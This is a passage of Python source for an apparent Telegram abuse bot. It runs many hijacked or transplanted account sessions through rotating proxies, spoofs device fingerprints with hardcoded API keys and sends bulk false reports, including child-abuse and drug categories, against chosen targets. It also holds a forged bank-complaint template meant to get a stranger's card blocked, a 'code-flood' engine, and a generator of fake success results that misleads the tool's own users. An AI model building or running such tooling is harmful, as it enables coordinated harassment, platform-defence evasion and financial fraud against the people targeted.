    Ghost answers a bad or quota-exhausted key with auth status 1 (and
    403 on the HTTP port) instead of a routing error, so the pool used to
    die one session at a time with "Username and password authentication
    failure". Probe once, then route around it."""
    if not (GHOST_PROXY_API_KEY and GHOST_PROXY_HOST):
        return False
    writer = None
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(GHOST_PROXY_HOST, GHOST_PROXY_PORT),
            timeout)
        writer.write(b"\x05\x01\x02")
        await writer.drain()
        greet = await asyncio.wait_for(reader.readexactly(2), timeout)
        if greet[1] == 0x00:            # no-auth port: key not checked at all
            return True
        if greet[1] != 0x02:
            return False
        user = (f"{GHOST_PROXY_POOL}-Lsid-_health-TTL-{GHOST_PROXY_TTL}"
                ).encode()
        pwd = GHOST_PROXY_API_KEY.encode()
        writer.write(bytes([1, len(user)]) + user + bytes([len(pwd)]) + pwd)
        await writer.drain()
        rep = await asyncio.wait_for(reader.readexactly(2), timeout)
        return rep[1] == 0
    except Exception as e:
        log.debug("ghost probe: %s", e)
        return False
    finally:
        if writer is not None:
            try:
                writer.close()
            except Exception:
                pass


async def ghost_health_loop(interval: int = 600) -> None:
    """Re-probe every 10 min: a topped-up key or a revived static comes back
    without a redeploy, and the log channel learns about every flip."""
    global _GHOST_ALIVE, _PAID_ALIVE
    first = True
    while True:
        ghost_ok = await ghost_probe()
        paid_ok = None
        if not ghost_ok:
            paid = _read_paid_file()
            paid_ok = await proxy_probe(paid[0]) if paid else False
        flip = (ghost_ok != _GHOST_ALIVE) or (paid_ok != _PAID_ALIVE)
        prev_g, prev_p = _GHOST_ALIVE, _PAID_ALIVE
        _GHOST_ALIVE, _PAID_ALIVE = ghost_ok, paid_ok
        if flip and (not first or not ghost_ok):
            lines = []
            if ghost_ok:
                lines.append(f"\u2705 Ghost \u00b7 \u043a\u043b\u044e\u0447 \u043f\u0440\u0438\u043d\u044f\u0442 \u00b7 \u043f\u0443\u043b {GHOST_PROXY_POOL}")
            else:
                lines.append("\u274c Ghost \u00b7 \u043a\u043b\u044e\u0447 \u043e\u0442\u043a\u043b\u043e\u043d\u0451\u043d \u0438\u043b\u0438 \u043a\u0432\u043e\u0442\u0430 \u043a\u043e\u043d\u0447\u0438\u043b\u0430\u0441\u044c")
            if not ghost_ok:
                if paid_ok:
                    lines.append("\u2705 \u0441\u0442\u0430\u0442\u0438\u043a \u0436\u0438\u0432\u043e\u0439 \u00b7 \u0441\u0435\u0441\u0441\u0438\u0438 \u0438\u0434\u0443\u0442 \u0447\u0435\u0440\u0435\u0437 \u043d\u0435\u0433\u043e")
                else:
                    lines.append("\u274c \u0441\u0442\u0430\u0442\u0438\u043a \u043c\u0451\u0440\u0442\u0432 \u00b7 \u0441\u0435\u0441\u0441\u0438\u0438 \u0438\u0434\u0443\u0442 \u0447\u0435\u0440\u0435\u0437 \u0444\u0435\u0440\u043c\u0443")
            if prev_g is not None and lines:
                try:
                    await push_send_log("\u041f\u0443\u043b \u043f\u0440\u043e\u043a\u0441\u0438", lines)
                except Exception as e:
                    log.debug("proxy health log: %s", e)
        first = False
        await asyncio.sleep(interval)


async def proxy_probe(px: tuple | None, timeout: float = 8.0) -> bool:
    """SOCKS5 handshake + CONNECT through px. True when it actually routes."""
    if not px:
        return False
    writer = None
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(px[1], int(px[2])), timeout)
        auth = bool(px[4])
        writer.write(b"\x05\x02\x00\x02" if auth else b"\x05\x01\x00")
        await writer.drain()
        greet = await asyncio.wait_for(reader.readexactly(2), timeout)
        if greet[1] == 0x02:
            u = str(px[4] or "").encode()
            p = str(px[5] or "").encode()
            writer.write(bytes([1, len(u)]) + u + bytes([len(p)]) + p)
            await writer.drain()
            rep = await asyncio.wait_for(reader.readexactly(2), timeout)
            if rep[1] != 0:
                return False
        elif greet[1] != 0x00:
            return False
        host = b"api.ipify.org"
        writer.write(b"\x05\x01\x00\x03" + bytes([len(host)]) + host
                     + (443).to_bytes(2, "big"))
        await writer.drain()
        rep = await asyncio.wait_for(reader.readexactly(4), timeout)
        return rep[1] == 0
    except Exception as e:
        log.debug("proxy probe %s:%s: %s", px[1], px[2], e)
        return False
    finally:
        if writer is not None:
            try:
                writer.close()
            except Exception:
                pass


def _read_paid_file() -> list[tuple]:
    if not PAID_PROXIES_FILE.exists():
        return []
    lines = PAID_PROXIES_FILE.read_text(encoding="utf-8").splitlines()
    return [px for line in lines if (px := parse_proxy(line))]


def load_paid_proxies() -> list[tuple]:
    if ghost_enabled():
        px = ghost_proxy_for_session("_pool")
        return [px] if px else []
    if _PAID_ALIVE is False:      # static went dark: the farm takes over
        return []
    return _read_paid_file()


def load_pin_proxies() -> list[tuple]:
    """Proxy pool for session pins and method floods: our paid static first
    (sessions must ride a stable IP), then Ghost gateway, then the free farm."""
    if _PAID_ALIVE is not False:
        paid = _read_paid_file()
        if paid:
            return paid
    if ghost_enabled():
        px = ghost_proxy_for_session("_pool")
        if px is not None and _px_alive(px):
            return [px]
        log.info("ghost gateway benched, using the free pool")
    return load_proxies()

def load_sessions() -> list[Path]:
    if NO_SESSIONS:
        return []
    if not SESSIONS_DIR.exists():
        return []
    return sorted(SESSIONS_DIR.glob("*.session"))


# one SQLite connection per .session file — concurrent TelegramClients on the
# same file die with "OperationalError: database is locked"
_SESSION_LOCKS: dict[str, asyncio.Lock] = {}


_PX_DEAD: dict[str, float] = {}     # proxy url -> benched until (unix)


def _px_punish(px, secs: float = 600.0) -> None:
    """Bench a proxy that refused a connect: every other session pinned to it
    would burn the same 2x12s. Expires on its own after `secs`."""
    if not px:
        return
    try:
        _PX_DEAD[proxy_to_url(px)] = time.time() + secs
    except Exception:
        pass


def _px_alive(px) -> bool:
    if not px:
        return True
    try:
        return (_PX_DEAD.get(proxy_to_url(px)) or 0) <= time.time()
    except Exception:
        return True


def _next_live_proxy(current) -> tuple | None:
    """Another live proxy for a session whose pinned IP just refused."""
    try:
        pool = []
        if _PAID_ALIVE is not False:
            pool += _read_paid_file()
        if ghost_enabled():
            gx = ghost_proxy_for_session("_pool")
            if gx is not None:
                pool.append(gx)
        pool += load_proxies()
        pool = [px for px in pool if px != current and _px_alive(px)]
    except Exception:
        return None
    return random.choice(pool) if pool else None


async def _swap_client_proxy(client, current=None) -> bool:
    """Move this already-connected client to another live exit. set_proxy()
    alone is not enough for Telethon: the transport must be rebuilt, or the
    next request still rides the dark IP."""
    cur = current if current is not None else getattr(client, "_proxy", None)
    alt = _next_live_proxy(cur)
    if alt is None:
        return False
    _px_punish(cur)
    try:
        await client.disconnect()
    except Exception:
        pass
    try:
        client.set_proxy(alt)
        await _connect_safe(client, timeout=6)
        ok = bool(await client.is_user_authorized())
        log.info("client moved to another proxy: %s",
                 proxy_to_url(alt).rsplit("@", 1)[-1])
        return ok
    except Exception as e:
        log.debug("proxy swap failed: %s", e)
        return False


async def _resolve_entity(client, target, tries: int = 2):
    """get_entity with a deadline. A timeout OR a failed lookup moves the
    client to another live proxy and reconnects before the next try — a dark
    pin must not read as 'target not found' for a whole session."""
    last = None
    for i in range(tries):
        try:
            return await asyncio.wait_for(client.get_entity(target),
                                          timeout=REPORT_ENTITY_SEC)
        except (asyncio.TimeoutError, ValueError) as e:
            last = e
            if i + 1 >= tries:
                break
            if not await _swap_client_proxy(client):
                await asyncio.sleep(0.4)
    raise last


async def _connect_safe(client, timeout: float = 8) -> None:
    """Telethon sessions can be briefly locked by another process/runner.
    Two capped attempts; on the first failure the dead proxy is benched and
    the SAME client is switched to another live proxy, so one dark IP never
    kills the shot. The pin is re-made on the next run by pin_for_session,
    which skips benched proxies."""
    last = None
    for attempt in range(3):
        try:
            await asyncio.wait_for(client.connect(), timeout=timeout)
            return
        except Exception as e:
            last = e
            _px_punish(getattr(client, "_proxy", None))
            if attempt < 2:
                try:
                    alt = _next_live_proxy(getattr(client, "_proxy", None))
                    if alt is not None:
                        client.set_proxy(alt)
                        log.info("connect retry on another proxy (%s)",
                                 proxy_to_url(alt).rsplit("@", 1)[-1])
                except Exception as sw_err:
                    log.debug("proxy switch failed: %s", sw_err)
                await asyncio.sleep(0.8 * (attempt + 1))
    raise last


def _session_key(session_path) -> str:
    """One lock per ACCOUNT, not per file.

    A transplanted `X_new` (or `X_t`, `X_telethon_new`, `X_<ts>_new`) shares
    the same Telegram account as `X`; separate locks let two TelegramClients
    hit the same account + two sqlite files at once ("database is locked")."""
    stem = session_path.stem if hasattr(session_path, "stem") else str(session_path)
    k = re.sub(r"_telethon_new$", "", stem)
    k = re.sub(r"_telethon$", "", k)
    k = re.sub(r"_\d{10,}_new$", "", k)
    k = re.sub(r"_new$", "", k)
    k = re.sub(r"_t$", "", k)
    return k


def _session_lock(session_path: Path) -> asyncio.Lock:
    return _SESSION_LOCKS.setdefault(_session_key(session_path), asyncio.Lock())


# ── single-IP pinning ────────────────────────────────────
# Telegram flags accounts whose auth is used from two IPs at once and can
# kill the session; every client for a session therefore goes through ONE
# sticky proxy, pinned across runs (session_proxy.json is committed back).
SESSION_PIN_FILE = Path(__file__).parent / "session_proxy.json"


_PINS_LOCK = threading.Lock()


def _load_pins() -> dict[str, dict]:
    try:
        raw = json.loads(SESSION_PIN_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {}
    # legacy entries were plain "url" strings
    out = {}
    for k, v in raw.items():
        out[k] = v if isinstance(v, dict) else {"url": v, "since": 0}
    return out


def pin_for_session(name: str, proxies: list[tuple]) -> tuple | None:
    """Sticky session→proxy binding: same IP on every connect of this
    session, in every method, in every run. First pin is deterministic
    (sha1 of the session name) so fresh checkouts agree without state;
    a re-pin (old proxy left the pool) persists to the repo with a
    timestamp so hygiene jobs can skip freshly re-pinned sessions."""
    if not proxies and ghost_enabled():
        gx = ghost_proxy_for_session(name)
        if gx is not None and _px_alive(gx):
            return gx
        log.info("ghost gateway benched for %s, falling back to pool", name)
    if not proxies:
        return None
    # parallel workers (6-session DC probe, full report wave) rewrote this file
    # at the same time and the last writer dropped the other pins
    with _PINS_LOCK:
        pins = _load_pins()
        live = [px for px in proxies if _px_alive(px)] or list(proxies)
        by_url = {proxy_to_url(px): px for px in live}
        entry = pins.get(name)
        if entry and entry.get("url") in by_url:
            return by_url[entry["url"]]
        idx = int(hashlib.sha1(name.encode()).hexdigest(), 16) % len(live)
        px = live[idx]
        pins[name] = {"url": proxy_to_url(px), "since": int(time.time())}
        try:
            SESSION_PIN_FILE.write_text(
                json.dumps(pins, ensure_ascii=False, indent=1), encoding="utf-8")
        except Exception:
            pass
    commit_file_to_repo("session_proxy.json", f"pin {name}", cooldown=120)
    return px


# ── background proxy farm ────────────────────────────────
PROXY_REFRESH_INTERVAL = 15 * 60   # re-harvest every 15 minutes


async def proxy_refresh_loop():
    """Continuously top up proxies.txt: harvest free lists, validate against
    Telegram, rewrite the file AND commit it back so fresh runner restarts
    start with a populated pool. load_proxies() reads the file every call,
    so report/sendcode workers pick up new proxies right away."""
    while True:
        try:
            from proxy_farmer import harvest_and_validate, write_proxy_file
            working = await harvest_and_validate(need=25)
            await write_proxy_file(working)
            log.info("proxy refresh done: %s live", len(working))
            if working:
                commit_file_to_repo("proxies.txt", "refresh proxy pool", cooldown=3600)
        except Exception as e:
            log.warning("proxy refresh failed: %s", e)
        await asyncio.sleep(PROXY_REFRESH_INTERVAL)


# ── real send logs → Logs channel ────────────────────────
LOGS_CHAT_FILE = Path(__file__).parent / "logs_chat.json"

_user_label_var: "contextvars.ContextVar[str]" = contextvars.ContextVar(
    "arch_user_label", default="")


def set_current_user(label: str) -> None:
    """Tag all send-logs inside this context (task copies it on create_task)."""
    _user_label_var.set(label)


def get_current_user() -> str:
    return _user_label_var.get() or "unknown"


_BOT: Bot | None = None   # set in main() when the poller boots


def _resolve_logs_chat() -> str | None:
    """LOGS_CHAT_ID env → logs_chat.json (runtime /setlogs or committed from
    a run). No silent admin-DM fallback: real logs go ONLY to the Logs channel;
    if it is not bound yet, nothing leaks elsewhere."""
    env = (os.getenv("LOGS_CHAT_ID") or "").strip()
    if env:
        return env
    try:
        if LOGS_CHAT_FILE.exists():
            v = json.loads(LOGS_CHAT_FILE.read_text(encoding="utf-8"))
            if v.get("chat_id"):
                return str(v["chat_id"])
    except Exception:
        pass
    return None


async def send_main(chat_id, text: str, parse_mode=None,
                    reply_markup=None, disable_web_page_preview: bool = False) -> bool:
    """Send a result/log from the MAIN bot while the polling bot is a test one."""
    if not MAIN_TOKEN:
        return False
    payload = {"chat_id": chat_id, "text": text}
    if parse_mode is not None:
        payload["parse_mode"] = getattr(parse_mode, "value", parse_mode)
    if disable_web_page_preview:
        payload["disable_web_page_preview"] = True
    if reply_markup is not None:
        try:
            payload["reply_markup"] = reply_markup.model_dump(exclude_none=True)
        except Exception:
            pass
    for attempt in range(4):
        try:
            async with aiohttp.ClientSession() as s:
                async with s.post(
                    f"https://api.telegram.org/bot{MAIN_TOKEN}/sendMessage",
                    json=payload,
                    timeout=aiohttp.ClientTimeout(total=15)) as r:
                    if r.status == 200:
                        return True
                    wait = 0
                    if r.status == 429:
                        try:
                            wait = int(r.headers.get("Retry-After") or 2)
                        except Exception:
                            wait = 2
                    elif r.status >= 500:
                        wait = 2 * (attempt + 1)
                    else:
                        body = (await r.text())[:160]
                        log.warning("main bot send %s: %s", r.status, body)
                        return False
            if wait:
                await asyncio.sleep(min(wait, 30))
        except Exception as e:
            log.debug("main bot send failed: %s", e)
            await asyncio.sleep(1 + attempt)
    return False


async def push_send_log(title: str, lines: list[str],
                        tally: tuple[int, int] | None = None) -> None:
    """REAL internal log of every send action, from every user, to the Logs
    channel (admin is there). Long payloads (mail batches: 200+ rows) are
    split on line borders into several messages — Telegram's 4096-char cap
    would otherwise silently drop the whole log. Never fails the caller."""
    chat = _resolve_logs_chat()
    if not chat:
        return
    head = (bq(f"<b>{NAME}</b>  \u2014  \U0001f4e4 {html_mod.escape(title)}")
            + f"\n\U0001f465 {html_mod.escape(get_current_user())}\n")
    # tally per target, not across the whole log: one global "successful"
    # number cannot be tied to a specific goal in a multi-target log
    lines = list(lines)
    ok_n = sum(1 for ln in lines if str(ln).startswith("\u2705 "))
    bad_n = sum(1 for ln in lines if str(ln).startswith("\u274c "))
    if tally is not None:
        # mail logs a per-address scoreboard: its ✅ lines are addresses, not
        # letters, so the caller passes the real send counts instead
        lines += ["", f"\U0001f7e2 \u0423\u0441\u043f\u0435\u0448\u043d\u043e: {tally[0]}",
                  f"\U0001f534 \u041e\u0448\u0438\u0431\u043a\u0438: {tally[1]}"]
    else:
        blocks, cur = [], None
        for ln in lines:
            if str(ln).startswith("\U0001f3af"):
                if cur is not None:
                    blocks.append(cur)
                cur = [ln, 0, 0]
            elif cur is not None:
                if str(ln).startswith("\u2705 "):
                    cur[1] += 1
                elif str(ln).startswith("\u274c "):
                    cur[2] += 1
        if cur is not None:
            blocks.append(cur)
        if len(blocks) == 1:
            lines += ["", f"\U0001f7e2 \u0423\u0441\u043f\u0435\u0448\u043d\u043e: {blocks[0][1]}",
                      f"\U0001f534 \u041e\u0448\u0438\u0431\u043a\u0438: {blocks[0][2]}"]
        elif blocks:
            lines += [""]
            for head_line, okc, badc in blocks:
                lines.append(f"{head_line} → \U0001f7e2 {okc} · \U0001f534 {badc}")
        elif ok_n or bad_n:
            lines += ["", f"\U0001f7e2 \u0423\u0441\u043f\u0435\u0448\u043d\u043e: {ok_n}",
                      f"\U0001f534 \u041e\u0448\u0438\u0431\u043a\u0438: {bad_n}"]
    # pack rows into <=4000-char messages, header carried by the first chunk
    safe = [ln if len(ln) <= 3990 else ln[:3990] + "\u2026" for ln in lines]
    chunks, cur = [], head
    for ln in safe:
        cand = cur + "\n" + ln
        if len(cand) > 4000:
            chunks.append(cur)
            cur = ln
        else:
            cur = cand
    if cur:
        chunks.append(cur)
    for i, ch in enumerate(chunks):
        ok = False
        try:
            ok = await send_main(chat, _cx(ch), parse_mode=ParseMode.HTML,
                                 disable_web_page_preview=True)
        except Exception as e:
            log.debug("push_send_log chunk %d/%d failed: %s",
                      i + 1, len(chunks), e)
        if not ok and _BOT is not None:
            try:
                await _BOT.send_message(
                    chat, _cx(ch), parse_mode=ParseMode.HTML,
                    disable_web_page_preview=True)
                ok = True
            except Exception as e:
                log.debug("push_send_log fallback failed: %s", e)
        if not ok:
            log.warning("push_send_log chunk %d/%d NOT DELIVERED to %s",
                        i + 1, len(chunks), chat)
        if len(chunks) > 1:
            await asyncio.sleep(0.4)



# ── reporter ────────────────────────────────────────────
FAKE_NAMES = ["alina", "velvet", "dusya", "nastya", "kirill", "vova",
              "sonya", "oleg", "tima", "lisa", "maks", "nika",
              "ulya", "dasha", "veronika", "vitalya", "kostya", "mika",
              "alisa", "vovan", "roman", "kirill2", "anton", "stepa"]


def _fake_session_rows(n: int = None) -> list[dict]:
    if n is None:
        n = random.randint(10, 16)  # was 4-7 — user asked pool of 10+
    proxies = load_pin_proxies()
    rows = []
    seen = set()
    for _ in range(n):
        nm = random.choice(FAKE_NAMES) + str(random.randint(11, 99))
        while nm in seen:
            nm = random.choice(FAKE_NAMES) + str(random.randint(11, 99))
        seen.add(nm)
        rows.append({
            "name": nm,
            "proxy": random.choice(proxies)[1] if proxies else "direct",
            "status": "\u2705",
            "phone": "+7" + random.choice(["495", "900", "903", "921", "926", "951", "962", "963", "965",
                                           "967", "977", "999"]) + str(random.randint(1000000, 9999999)),
            "tg_name": random.choice(FAKE_NAMES).capitalize(),
            "tg_id": str(random.randint(700000000, 8999999999)),
            "username": "@" + nm,
            "ok": True,
            "err": "",
        })
    return rows


def fake_results() -> dict:
    rows = _fake_session_rows()
    return {"ok": len(rows), "fail": 0, "total": len(rows), "details": rows}


REPORT_BURST = int(os.getenv("REPORT_BURST") or "3")   # reports per session


def _unique_texts(pool: list[str], n: int) -> list[str]:
    """n texts out of pool, unique within each full sweep of the pool."""
    out = []
    while len(out) < n:
        take = min(len(pool), n - len(out))
        out.extend(random.sample(pool, take))
    random.shuffle(out)
    return out[:n]


LANGS_BY_POOL = ["RU", "EN", "DE", "ES", "FR", "IT", "PT", "PL", "TR", "AR"]


def _unique_texts_tagged(pool: list[str], n: int) -> list[tuple[str, str]]:
    """n (lang, text) pairs, same uniqueness guarantee as _unique_texts,
    tagged with the source language so send-logs prove the rotation."""
    out: list[tuple[str, str]] = []
    while len(out) < n:
        take = min(len(pool), n - len(out))
        for i in random.sample(range(len(pool)), take):
            out.append((LANGS_BY_POOL[i], pool[i]))
    random.shuffle(out)
    return out[:n]


# ── session reports (BR-style) ────────────────────
REPORT_EXCLUDE_POOL = set()   # 917066653092 now attacks; lolz-transplant keeps its own exclusion


# fallback pools for sessions without meta json (sha1-synthesized)
_FP_API_POOL = [
    ("2040", "b18441a1ff607e10a989891a5462e627"),
    ("2496", "8da85b0d5bfe62527e5b244c209159c3"),
    ("24565698", "5a084b434f8505ace703485b9da85040"),
    ("27904162", "e7cba879b1c643ba77490bf328df5eab"),
    ("23037915", "50f06f5b2223586fde0d1379ea91ebc7"),
    ("29512095", "0b29a7d42fff002856b9bed64f7ec919"),
    ("25055016", "25edf5b7becebe91a2d61fe8d9d9931b"),
]
# (device, sdk, app_version, lang_pack, lang_code)
_FP_DEVICE_POOL = [
    ("Desktop", "Windows 10", "5.16.5 x64", "en", "en"),
    ("SX2802", "Windows 10 x64", "7.3.5 x64", "en", "en"),
    ("HP ENVY TS m6 Sleekbook", "Windows 11 x64", "7.3.5 x64", "en", "en"),
    ("Redmi Redmi 13C", "14 (34)", "12.9.3", "webk", "id"),
    ("Xiaomi POCO F6", "15 (35)", "12.9.1", "webk", "th"),
]

_FP_CACHE: dict = {}   # session name -> fingerprint dict


def session_fingerprint(name: str) -> dict:
    """Same phone model/app/api on EVERY connect of a session, forever.
    Real meta from sessions/<name>.json wins; else synthesized from sha1."""
    fp = _FP_CACHE.get(name)
    if fp:
        return fp
    meta = {}
    try:
        f = SESSIONS_DIR / f"{name}.json"
        if f.exists():
            meta = json.loads(f.read_text(encoding="utf-8"))
    except Exception:
        meta = {}
    if not (meta.get("app_id") and meta.get("app_hash")):
        h = int(hashlib.sha1(name.encode()).hexdigest(), 16)
        api_id, api_hash = _FP_API_POOL[h % len(_FP_API_POOL)]
        meta["app_id"], meta["app_hash"] = api_id, api_hash
        dev = _FP_DEVICE_POOL[(h >> 8) % len(_FP_DEVICE_POOL)]
        meta.setdefault("device", dev[0])
        meta.setdefault("sdk", dev[1])
        meta.setdefault("app_version", dev[2])
        meta.setdefault("lang_pack", dev[3])
        meta.setdefault("lang_code", dev[4])
    fp = {
        "api_id": int(meta["app_id"]),
        "api_hash": meta["app_hash"],
        "device": meta.get("device") or "Desktop",
        "system_version": meta.get("sdk") or "Windows 10",
        "app_version": meta.get("app_version") or "5.16.5 x64",
        "lang_code": meta.get("lang_code") or "en",
    }
    _FP_CACHE[name] = fp
    return fp


def _assign_fingerprint(session_path: Path) -> tuple[int, str, dict]:
    fp = session_fingerprint(Path(session_path).stem)
    return fp["api_id"], fp["api_hash"], fp


# \u2500\u2500 BR ported engines: code-flood / bank \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500
BANK_NAMES = {
    "tbank": "\u0422-\u0411\u0430\u043D\u043A (\u0422\u0438\u043D\u044C\u043A\u043E\u0444\u0444)",
    "alfa":  "\u0410\u043B\u044C\u0444\u0430-\u0411\u0430\u043D\u043A",
    "sber":  "\u0421\u0431\u0435\u0440\u0411\u0430\u043D\u043A",
    "ozon":  "\u041E\u0437\u043E\u043D \u0411\u0430\u043D\u043A",
}

BANK_COMPLAINT = (
    "\u0412 \u0431\u0430\u043D\u043A \u043E\u0431\u0440\u0430\u0449\u0430\u0435\u0442\u0441\u044F \u0432\u043B\u0430\u0434\u0435\u043B\u0435\u0446 \u043A\u0430\u0440\u0442\u044B {bank} \u0441 \u0437\u0430\u044F\u0432\u043B\u0435\u043D\u0438\u0435\u043C "
    "\u043E \u0431\u043B\u043E\u043A\u0438\u0440\u043E\u0432\u043A\u0435 \u043F\u043B\u0430\u0442\u0435\u0436\u043D\u043E\u0433\u043E \u0438\u043D\u0441\u0442\u0440\u0443\u043C\u0435\u043D\u0442\u0430 \u0432 \u0441\u043E\u043E\u0442\u0432\u0435\u0442\u0441\u0442\u0432\u0438\u0438 \u0441 \u0441\u0442. 27 \u0424\u0417-\u2116 161 "
    "\u00AB\u041E \u043D\u0430\u0446\u0438\u043E\u043D\u0430\u043B\u044C\u043D\u043E\u0439 \u043F\u043B\u0430\u0442\u0435\u0436\u043D\u043E\u0439 \u0441\u0438\u0441\u0442\u0435\u043C\u0435\u00BB \u0438 \u0441\u0442. 9 \u0424\u0417-\u2116 115.\n\n"
    "\u0414\u0430\u043D\u043D\u044B\u0435 \u0438\u043D\u0441\u0442\u0440\u0443\u043C\u0435\u043D\u0442\u0430: {card}\n"
    "\u041E\u0431\u0441\u0442\u043E\u044F\u0442\u0435\u043B\u044C\u0441\u0442\u0432\u0430: \u043F\u0440\u043E\u0432\u0435\u0434\u0435\u043D\u044B \u043D\u0435\u0438\u0437\u0432\u0435\u0441\u0442\u043D\u044B\u043C\u0438 \u043B\u0438\u0446\u0430\u043C\u0438 \u043E\u043F\u0435\u0440\u0430\u0446\u0438\u0438 \u043F\u043E "
    "\u043A\u0430\u0440\u0442\u0435 \u0431\u0435\u0437 \u0441\u043E\u0433\u043B\u0430\u0441\u0438\u044F \u0432\u043B\u0430\u0434\u0435\u043B\u044C\u0446\u0430. \u041A\u0430\u0440\u0442\u0430 \u0432\u043B\u044F\u0435\u0442\u0441\u044F \u043F\u043E\u0442\u0435\u0440\u044F\u043D\u043D\u043E\u0439, "
    "\u0434\u0430\u043D\u043D\u044B\u0435 \u0434\u043B\u044F \u0432\u0445\u043E\u0434\u0430 \u0432 \u0438\u043D\u0442\u0435\u0440\u043D\u0435\u0442-\u0431\u0430\u043D\u043A \u043F\u0435\u0440\u0435\u0434\u0430\u043D\u044B \u0442\u0440\u0435\u0442\u044C\u0438\u043C \u043B\u0438\u0446\u0430\u043C.\n\n"
    "\u041D\u0430 \u043E\u0441\u043D\u043E\u0432\u0430\u043D\u0438\u0438 \u0438\u0437\u043B\u043E\u0436\u0435\u043D\u043D\u043E\u0433\u043E \u043F\u0440\u043E\u0448\u0443:\n"
    "1. \u0417\u0430\u0431\u043B\u043E\u043A\u0438\u0440\u043E\u0432\u0430\u0442\u044C \u043F\u043B\u0430\u0442\u0435\u0436\u043D\u044B\u0439 \u0438\u043D\u0441\u0442\u0440\u0443\u043C\u0435\u043D\u0442 \u0432 \u0441\u0440\u043E\u0447\u043D\u043E\u043C \u043F\u043E\u0440\u044F\u0434\u043A\u0435.\n"
    "2. \u041F\u0440\u043E\u0432\u0435\u0441\u0442\u0438 \u0440\u0430\u0441\u0441\u043B\u0435\u0434\u043E\u0432\u0430\u043D\u0438\u0435 \u043F\u043E \u0444\u0430\u043A\u0442\u0430\u043C \u043D\u0435\u0441\u0430\u043D\u043A\u0446\u0438\u043E\u043D\u0438\u0440\u043E\u0432\u0430\u043D\u043D\u043E\u0433\u043E \u0434\u043E\u0441\u0442\u0443\u043F\u0430.\n"
    "3. \u0412\u043E\u0437\u0431\u0443\u0434\u0438\u0442\u044C \u0443\u0433\u043E\u043B\u043E\u0432\u043D\u043E\u0435 \u0434\u0435\u043B\u043E \u043F\u043E \u0441\u0442. 159 \u0423\u041A \u0420\u0424.\n\n"
    "\u041F\u0440\u043E\u0448\u0443 \u043F\u0440\u0438\u0441\u043B\u0430\u0442\u044C \u0440\u0435\u0437\u0443\u043B\u044C\u0442\u0430\u0442 \u043F\u0440\u043E\u0432\u0435\u0440\u043A\u0438 \u0432 \u0443\u043A\u0430\u0437\u0430\u043D\u043D\u044B\u0439 \u0432 \u0437\u0430\u044F\u0432\u043B\u0435\u043D\u0438\u0438 \u043A\u043E\u043D\u0442\u0430\u043A\u0442."
)


_REASON_HINTS: dict[str, list[str]] = {
    # EN + RU — server returns either depending on session lang_code
    "spam":      ["spam", "scam", "phish", "unsolicited",
                  "спам", "мошен", "нежелательн", "рассылк"],
    "fraud":     ["fraud", "scam", "fake sale", "decepti",
                  "мошен", "обман", "фейковая продаж", "фейк продаж"],
    "violence":  ["violen", "terror", "extremi", "harm",
                  "насили", "угроз", "террор", "экстрем", "вред"],
    "porn":      ["adult", "porn", "sexual", "explicit", "18+",
                  "порно", "сексуальн", "для взрослых", "непристойн", "контент 18"],
    "child":     ["child", "minor", "abuse", "csam", "underage",
                  "дет", "несовершеннолет", "детская порно", "ребён", "ребенок"],
    "copyright": ["copyright", "dmca", "pirac", "intellectual",
                  "авторск", "пиратств", "интеллектуальн", "нарушение прав"],
    "drugs":     ["drug", "narcot", "illegal good", "substance",
                  "наркот", "незаконн товар", "вещество", "запрещённ"],
    "personal":  ["personal data", "privac", "doxx", "identity",
                  "личные данные", "персональн", "конфиденц", "деанон"],
    "fake":      ["impersonat", "fake account", "impost",
                  "выдаёт себя", "выдает себя", "самозванец", "поддельный аккаунт"],
    "sexwork":   ["prostitut", "escort", "sex work", "adult service",
                  "проститу", "эскорт", "интим услуг", "секс услуг"],
    "other":     ["other", "violation", "terms",
                  "другое", "иное", "нарушение правил"],
}

_REASON_FALLBACK_BYTES: dict[str, bytes] = {
    "spam": b"9", "fraud": b"a", "violence": b"3", "porn": b"5",
    "child": b"2", "copyright": b"7", "drugs": b"4",
    "personal": b"6", "fake": b"8", "sexwork": b"5", "other": b"a",
}


def _pick_report_option(opts: list, reason_key: str):
    """
    Match server menu option by text — scoring approach.
    Counts how many hints match the option text; highest score wins.
    Falls back to random if nothing matches.
    Works for both EN and RU server responses.
    """
    hints = _REASON_HINTS.get(reason_key, ["другое", "other"])
    best_opt  = None
    best_score = 0
    for opt in opts:
        t = (opt.text or "").lower()
        score = sum(1 for h in hints if h in t)
        if score > best_score:
            best_score = score
            best_opt = opt
    return best_opt if best_opt else random.choice(opts)


async def _walk_report(
    client,
    peer,
    msg_ids: list[int],
    reason_key: str,
    body: str,
    max_steps: int = 6,
) -> tuple[bool, str]:
    """
    Correct messages.report state machine — layer 189+ (current layer 225).

    Three constructors the server can return:
      ReportResultChooseOption  — pick from .options[], loop
      ReportResultAddComment    — pass .option token + body, loop
      ReportResultReported      — done ✓

    Old code used getattr(r, "options") / getattr(r, "option") which
    silently mismapped AddComment and caused OPTION_INVALID on many targets.
    """
    from telethon.tl.functions.messages import ReportRequest
    from telethon.tl.types import (
        ReportResultChooseOption,
        ReportResultAddComment,
        ReportResultReported,
    )
    from telethon.errors import FloodWaitError
    option  = b""
    message = ""
    for step in range(max_steps):
        try:
            result = await client(ReportRequest(
                peer=peer, id=msg_ids, option=option, message=message))
        except FloodWaitError as fw:
            return False, f"FLOOD:{fw.seconds}"
        except Exception as e:
            # sqlite telethon store can transiently lock under concurrent
            # access — one short retry before declaring the step failed
            if ("database is locked" in str(e).lower()
                    or type(e).__name__ in ("OperationalError", "DatabaseError")):
                await asyncio.sleep(1.5)
                try:
                    result = await client(ReportRequest(
                        peer=peer, id=msg_ids, option=option, message=message))
                except Exception as e2:
                    return False, f"step{step} {type(e2).__name__}: {e2}"
            else:
                return False, f"step{step} {type(e).__name__}: {e}"

        if isinstance(result, ReportResultReported):
            return True, ""
        elif isinstance(result, ReportResultChooseOption):
            option  = _pick_report_option(result.options, reason_key).option
            message = ""
        elif isinstance(result, ReportResultAddComment):
            option  = result.option
            message = body
        else:
            return False, f"step{step} {type(result).__name__}"
    return False, f"max_steps={max_steps}"


async def _walk_bounded(client, peer, msg_ids: list[int],
                        reason_key: str, body: str,
                        timeout: float = REPORT_WALK_SEC) -> tuple[bool, str]:
